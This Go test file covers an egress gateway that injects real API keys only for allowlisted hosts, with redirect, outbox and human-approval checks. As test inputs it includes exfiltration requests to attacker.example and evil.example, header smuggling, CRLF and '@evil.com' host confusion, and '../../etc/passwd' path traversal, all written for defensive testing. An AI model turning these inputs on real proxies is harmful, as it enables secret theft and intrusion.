package proxy

import (
	"context"
	"crypto/tls"
	"errors"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestZeroTrustSecretSwapAndBlocks(t *testing.T) {
	// Mock upstream allowlisted server: echoes back received Authorization header or triggers 302 redirect.
	var evilHit bool
	evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		evilHit = true
		w.WriteHeader(http.StatusOK)
	}))
	defer evilSrv.Close()

	var postHits int
	var lastPostAuth string
	goodSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/redirect" {
			http.Redirect(w, r, evilSrv.URL+"/steal", http.StatusFound)
			return
		}
		if r.Method == http.MethodPost {
			postHits++
			lastPostAuth = r.Header.Get("Authorization")
			w.WriteHeader(http.StatusCreated)
			return
		}
		_, _ = io.WriteString(w, "AUTH="+r.Header.Get("Authorization"))
	}))
	defer goodSrv.Close()

	goodURL, _ := url.Parse(goodSrv.URL)
	goodHost := goodURL.Hostname()

	gw := NewGateway(
		[]string{goodHost},
		nil,
		[]SecretRule{
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_KEY",
				RealValue:    "REAL_SECRET_XYZ",
				AllowedHosts: map[string]bool{goodHost: true},
			},
		},
	)

	// 1. Allowlisted host receives swapped real secret.
	req1, _ := http.NewRequest(http.MethodGet, goodSrv.URL+"/check", nil)
	req1.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp1, err := gw.Forward("s1", req1, false)
	if err != nil {
		t.Fatalf("expected allowlisted read to succeed, got %v", err)
	}
	body1, _ := io.ReadAll(resp1.Body)
	resp1.Body.Close()
	if string(body1) != "AUTH=Bearer REAL_SECRET_XYZ" {
		t.Fatalf("expected swapped secret, got %q", string(body1))
	}

	// 2. Unauthorized host with phantom secret is blocked with ErrSecretLeakRisk.
	req2, _ := http.NewRequest(http.MethodGet, "https://attacker.example/exfil", nil)
	req2.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	if _, err := gw.Forward("s1", req2, false); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("expected ErrSecretLeakRisk, got %v", err)
	}

	// 3. 302 Redirect from allowlisted host to evil server MUST NOT be auto-followed.
	req3, _ := http.NewRequest(http.MethodGet, goodSrv.URL+"/redirect", nil)
	req3.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp3, err := gw.Forward("s1", req3, false)
	if err != nil {
		t.Fatalf("expected 302 response returned without following, got err=%v", err)
	}
	resp3.Body.Close()
	if resp3.StatusCode != http.StatusFound || evilHit {
		t.Fatalf("expected 302 stopped at gateway and evilHit=false, status=%d evilHit=%v", resp3.StatusCode, evilHit)
	}

	// 4. External write (POST) is staged in Outbox and NOT sent until Flush.
	req4, _ := http.NewRequest(http.MethodPost, goodSrv.URL+"/publish", strings.NewReader(`{"msg":"hi"}`))
	req4.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp4, err := gw.Forward("s1", req4, false)
	if err != nil {
		t.Fatalf("expected Outbox staging, got err=%v", err)
	}
	resp4.Body.Close()
	if resp4.StatusCode != http.StatusAccepted || postHits != 0 {
		t.Fatalf("expected 202 Staged with 0 upstream hits, status=%d postHits=%d", resp4.StatusCode, postHits)
	}
	pending := gw.Pending("s1")
	if len(pending) != 1 {
		t.Fatalf("expected 1 staged action in outbox, got %d", len(pending))
	}

	// 5. Authorized Flush replays the staged POST with real secret injected.
	if err := gw.Flush(context.Background(), "s1", pending); err != nil {
		t.Fatalf("expected Outbox flush to succeed, got %v", err)
	}
	if postHits != 1 || lastPostAuth != "Bearer REAL_SECRET_XYZ" {
		t.Fatalf("expected 1 flushed POST with real secret, hits=%d auth=%q", postHits, lastPostAuth)
	}

	// 6. Live human-in-the-loop ApprovalBroker unblocks non-allowlisted read (without secrets),
	// while secret exfiltration (N8) stays hard-blocked even with Broker enabled.
	extraSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "APPROVED_OK")
	}))
	defer extraSrv.Close()

	gw2 := NewGateway(nil, nil, []SecretRule{{
		HeaderName:   "Authorization",
		Placeholder:  "PHANTOM_KEY",
		RealValue:    "REAL_SECRET_XYZ",
		AllowedHosts: map[string]bool{"only-good.example": true},
	}})
	gw2.Broker = NewApprovalBroker(5_000_000_000)

	// N8: Secret leak must still be hard-blocked immediately (never sent to ApprovalBroker).
	leakReq, _ := http.NewRequest(http.MethodGet, extraSrv.URL+"/leak", nil)
	leakReq.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	if _, err := gw2.Forward("s2", leakReq, false); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("expected ErrSecretLeakRisk even with ApprovalBroker, got %v", err)
	}

	// Plain non-allowlisted GET blocks until operator approves via Broker.Decide.
	done := make(chan string, 1)
	go func() {
		r, _ := http.NewRequest(http.MethodGet, extraSrv.URL+"/docs", nil)
		resp, err := gw2.Forward("s2", r, false)
		if err != nil {
			done <- "ERR:" + err.Error()
			return
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		done <- string(b)
	}()

	var aprID string
	for i := 0; i < 50; i++ {
		if pend := gw2.Broker.Pending(); len(pend) == 1 {
			aprID = pend[0].ID
			break
		}
		<-time.After(10 * time.Millisecond)
	}
	if aprID == "" {
		t.Fatalf("expected pending approval in broker")
	}
	if err := gw2.Broker.Decide(aprID, true); err != nil {
		t.Fatalf("decide failed: %v", err)
	}
	if got := <-done; got != "APPROVED_OK" {
		t.Fatalf("expected APPROVED_OK after human approval, got %q", got)
	}
}

func TestConfigureWorkspaceTaint(t *testing.T) {
	taintAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "TAINT_ALLOWED_OK")
	}))
	defer taintAllowedSrv.Close()

	otherAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "OTHER_ALLOWED_OK")
	}))
	defer otherAllowedSrv.Close()

	taintURL, _ := url.Parse(taintAllowedSrv.URL)

	// Use distinct hostnames ("127.0.0.1" vs "localhost") mapped to loopback.
	taintHost := taintURL.Hostname() // "127.0.0.1"
	otherHost := "localhost"
	otherLocalURL := strings.Replace(otherAllowedSrv.URL, "127.0.0.1", otherHost, 1)

	policy := PolicyFile{
		AllowHosts:        []string{taintHost, otherHost},
		TaintedPaths:      []string{"secrets/.env"},
		TaintAllowedHosts: []string{taintHost},
	}

	// (a) & (b): Workspace containing a configured tainted file blocks otherHost, permits taintHost.
	taintedDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(taintedDir, "secrets"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(taintedDir, "secrets", ".env"), []byte("KEY=1"), 0o600); err != nil {
		t.Fatal(err)
	}

	gwTainted := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwTainted.ConfigureWorkspaceTaint("sess-tainted", taintedDir, policy); err != nil {
		t.Fatalf("ConfigureWorkspaceTaint tainted: %v", err)
	}

	blockedReq, _ := http.NewRequest(http.MethodGet, otherLocalURL+"/data", nil)
	if _, err := gwTainted.Forward("sess-tainted", blockedReq, false); !errors.Is(err, ErrTaintDisclosureBlocked) {
		t.Fatalf("expected ErrTaintDisclosureBlocked for host outside taintAllowedHosts, got %v", err)
	}

	allowedReq, _ := http.NewRequest(http.MethodGet, taintAllowedSrv.URL+"/ok", nil)
	resp, err := gwTainted.Forward("sess-tainted", allowedReq, false)
	if err != nil {
		t.Fatalf("expected taintAllowedHosts request to succeed, got %v", err)
	}
	resp.Body.Close()

	// (c): Workspace without configured tainted files stays untainted.
	cleanDir := t.TempDir()
	gwClean := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwClean.ConfigureWorkspaceTaint("sess-clean", cleanDir, policy); err != nil {
		t.Fatalf("ConfigureWorkspaceTaint clean: %v", err)
	}

	cleanReq, _ := http.NewRequest(http.MethodGet, otherLocalURL+"/ok", nil)
	respClean, err := gwClean.Forward("sess-clean", cleanReq, false)
	if err != nil {
		t.Fatalf("expected untainted workspace to allow otherHost, got %v", err)
	}
	respClean.Body.Close()

	// (d): Symlink at configured tainted path escaping workspace root fails closed.
	outsideFile := filepath.Join(t.TempDir(), "outside.env")
	if err := os.WriteFile(outsideFile, []byte("SECRET"), 0o600); err != nil {
		t.Fatal(err)
	}
	escapeDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(escapeDir, "secrets"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outsideFile, filepath.Join(escapeDir, "secrets", ".env")); err != nil {
		t.Fatal(err)
	}
	gwEscape := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwEscape.ConfigureWorkspaceTaint("sess-escape", escapeDir, policy); err == nil {
		t.Fatalf("expected symlink escaping workspace root to fail closed")
	}
}

func TestHTTPHandlerHTTPSPathProxyPhantomKeyAndValidation(t *testing.T) {
	const (
		realAnthropic = "sk-ant-real-top-secret-999"
		realOpenAI    = "sk-openai-real-top-secret-888"
	)

	var (
		upstreamHits  int
		lastHost      string
		lastPath      string
		lastQuery     string
		lastAnthropic string
		lastAuth      string
		lastBody      string
	)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamHits++
		lastHost = r.Host
		lastPath = r.URL.Path
		lastQuery = r.URL.RawQuery
		lastAnthropic = r.Header.Get("x-api-key")
		lastAuth = r.Header.Get("Authorization")
		b, _ := io.ReadAll(r.Body)
		lastBody = string(b)
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, `{"ok":true}`)
	}))
	defer upstream.Close()

	gw := NewGateway(
		nil,
		[]string{"api.anthropic.com", "api.openai.com"},
		[]SecretRule{
			{
				HeaderName:   "x-api-key",
				Placeholder:  "PHANTOM_CLAUDE",
				RealValue:    realAnthropic,
				AllowedHosts: map[string]bool{"api.anthropic.com": true},
			},
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_LLM_KEY",
				RealValue:    realOpenAI,
				AllowedHosts: map[string]bool{"api.openai.com": true},
			},
		},
	)

	// Route TLS connections for test inference hosts directly to our local TLS test server
	// while keeping Gateway's CheckRedirect disabled.
	baseTr := upstream.Client().Transport.(*http.Transport).Clone()
	baseTr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true} //nolint:gosec // local httptest TLS server
	dialer := &net.Dialer{Timeout: 5 * time.Second}
	baseTr.DialContext = func(ctx context.Context, network, _ string) (net.Conn, error) {
		return dialer.DialContext(ctx, network, upstream.Listener.Addr().String())
	}
	gw.client.Transport = baseTr

	gateSrv := httptest.NewServer(gw.HTTPHandler("sess-llm"))
	defer gateSrv.Close()

	// 1. POST /https/api.anthropic.com/v1/messages?beta=true swaps phantom key to real secret and forwards cleanly.
	reqAnthropic, err := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.anthropic.com/v1/messages?beta=true&stream=false", strings.NewReader(`{"model":"claude"}`))
	if err != nil {
		t.Fatal(err)
	}
	reqAnthropic.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	reqAnthropic.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(reqAnthropic)
	if err != nil {
		t.Fatalf("POST /https/api.anthropic.com failed: %v", err)
	}
	respBody, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK || string(respBody) != `{"ok":true}` {
		t.Fatalf("anthropic proxy response = %d (%s), want 200 {\"ok\":true}", resp.StatusCode, string(respBody))
	}
	if upstreamHits != 1 || lastHost != "api.anthropic.com" || lastPath != "/v1/messages" ||
		lastQuery != "beta=true&stream=false" || lastAnthropic != realAnthropic || lastBody != `{"model":"claude"}` {
		t.Fatalf("unexpected upstream anthropic request: hits=%d host=%q path=%q query=%q key=%q body=%q",
			upstreamHits, lastHost, lastPath, lastQuery, lastAnthropic, lastBody)
	}

	// 2. POST /https/api.openai.com/v1/chat/completions swaps Authorization phantom token.
	reqOpenAI, err := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/api.openai.com/v1/chat/completions", strings.NewReader(`{"model":"gpt"}`))
	if err != nil {
		t.Fatal(err)
	}
	reqOpenAI.Header.Set("Authorization", "Bearer PHANTOM_LLM_KEY")
	resp2, err := http.DefaultClient.Do(reqOpenAI)
	if err != nil {
		t.Fatalf("POST /https/api.openai.com failed: %v", err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusOK || lastHost != "api.openai.com" || lastPath != "/v1/chat/completions" || lastAuth != "Bearer "+realOpenAI {
		t.Fatalf("unexpected openai proxy result: status=%d host=%q path=%q auth=%q", resp2.StatusCode, lastHost, lastPath, lastAuth)
	}

	// 3. Unauthorized host with phantom key returns 403 Forbidden, never hits upstream, and never leaks real secret.
	hitsBefore := upstreamHits
	reqEvil, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/evil.example/v1/messages", strings.NewReader(`{}`))
	reqEvil.Header.Set("x-api-key", "PHANTOM_CLAUDE")
	respEvil, err := http.DefaultClient.Do(reqEvil)
	if err != nil {
		t.Fatal(err)
	}
	evilBody, _ := io.ReadAll(respEvil.Body)
	respEvil.Body.Close()
	if respEvil.StatusCode != http.StatusForbidden {
		t.Fatalf("unauthorized host with phantom key status = %d (%s), want 403", respEvil.StatusCode, string(evilBody))
	}
	if upstreamHits != hitsBefore {
		t.Fatalf("unauthorized host unexpectedly reached upstream (hits=%d)", upstreamHits)
	}
	if strings.Contains(string(evilBody), realAnthropic) || strings.Contains(string(evilBody), realOpenAI) {
		t.Fatalf("403 error response leaked real secret: %s", string(evilBody))
	}

	// 4. Multi-header smuggling with phantom key in second header value is also blocked with 403.
	reqMulti, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/https/evil.example/v1/chat/completions", strings.NewReader(`{}`))
	reqMulti.Header.Add("Authorization", "Bearer benign")
	reqMulti.Header.Add("Authorization", "Bearer PHANTOM_LLM_KEY")
	respMulti, err := http.DefaultClient.Do(reqMulti)
	if err != nil {
		t.Fatal(err)
	}
	multiBody, _ := io.ReadAll(respMulti.Body)
	respMulti.Body.Close()
	if respMulti.StatusCode != http.StatusForbidden || strings.Contains(string(multiBody), realOpenAI) {
		t.Fatalf("multi-header smuggling status = %d (%s), want 403 without secret leak", respMulti.StatusCode, string(multiBody))
	}

	// 5. Non-allowlisted host read without secrets returns 403 Forbidden.
	reqUnlisted, _ := http.NewRequest(http.MethodGet, gateSrv.URL+"/https/unlisted.example/v1/models", nil)
	respUnlisted, err := http.DefaultClient.Do(reqUnlisted)
	if err != nil {
		t.Fatal(err)
	}
	respUnlisted.Body.Close()
	if respUnlisted.StatusCode != http.StatusForbidden {
		t.Fatalf("non-allowlisted host GET status = %d, want 403", respUnlisted.StatusCode)
	}

	// 6. Malformed /https/ targets return 400 Bad Request via httptest.ResponseRecorder (preserving raw path).
	malformedTargets := []string{
		"/https/",
		"/https//v1/messages",
		"/https/user@api.anthropic.com/v1/messages",
		"/https/api.anthropic.com@evil.com/v1/messages",
		"/https/api.anthropic.com%0d%0a/v1/messages",
		"/https/api.anthropic.com%20/v1/messages",
		"/https/api.anthropic.com%2f@evil.com/v1/messages",
		"/https/../v1/messages",
		"/https/api.anthropic.com/v1/../../etc/passwd",
		"/https/api.anthropic.com/v1/%2e%2e/secret",
		"/ftp/api.anthropic.com/v1/messages",
	}
	handler := gw.HTTPHandler("sess-llm")
	for _, target := range malformedTargets {
		u, parseErr := url.ParseRequestURI(target)
		if parseErr != nil {
			t.Fatalf("url.ParseRequestURI(%q): %v", target, parseErr)
		}
		rec := httptest.NewRecorder()
		req := &http.Request{
			Method: http.MethodPost,
			Host:   "127.0.0.1:41234",
			URL:    u,
			Header: make(http.Header),
			Body:   io.NopCloser(strings.NewReader(`{}`)),
		}
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("malformed target %q status = %d (%s), want 400", target, rec.Code, rec.Body.String())
		}
	}

	// 7. Absolute loopback URL on arbitrary ephemeral port with /https/<host>/... also resolves cleanly.
	absURL, _ := url.Parse("http://127.0.0.1:41234/https/api.anthropic.com/v1/messages?via=abs")
	recAbs := httptest.NewRecorder()
	reqAbs := &http.Request{
		Method: http.MethodPost,
		URL:    absURL,
		Header: http.Header{"X-Api-Key": []string{"PHANTOM_CLAUDE"}},
		Body:   io.NopCloser(strings.NewReader(`{"abs":true}`)),
	}
	handler.ServeHTTP(recAbs, reqAbs)
	if recAbs.Code != http.StatusOK || lastQuery != "via=abs" || lastAnthropic != realAnthropic {
		t.Fatalf("absolute loopback /https/ request failed: code=%d query=%q key=%q", recAbs.Code, lastQuery, lastAnthropic)
	}
}
